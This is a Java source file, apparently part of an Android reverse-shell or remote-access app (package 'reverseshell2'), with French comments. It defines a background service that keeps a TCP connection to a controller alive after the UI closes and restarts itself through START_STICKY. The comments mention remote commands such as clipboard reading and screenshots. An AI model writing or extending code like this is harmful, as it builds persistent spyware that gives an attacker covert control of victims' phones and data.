package com.example.reverseshell2;

import android.app.Service;
import android.content.Intent;
import android.os.IBinder;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.content.ContextCompat;

/**
 * mainService : maintien la connexion TCP en arriere-plan (headless).
 * Demarre un TcpClient qui gere le handshake + protocole multi-client.
 * Survivant a l'arret de l'UI (onPause/onDestroy de MainActivity).
 */
public class mainService extends Service {
    static String TAG = "mainServiceClass";
    private TcpClient tcpClient;

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d(TAG, "in");

        // [FIX] garde anti-doublon : START_STICKY peut rappeler onStartCommand,
        // ne pas empiler plusieurs TcpClient / connexions.
        if (tcpClient == null || !tcpClient.isRunning()) {
            // Pas d'Activity disponible ici (mode headless) : TcpClient fonctionne en mode degrade
            // pour les commandes necessitant l'UI (clipboard, screenshot, etc.).
            tcpClient = new TcpClient(null, getApplicationContext());
            tcpClient.start();
        }

        new jumper(getApplicationContext()).init();
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if (tcpClient != null) {
            tcpClient.stopClient();
            tcpClient = null;
        }
    }
}
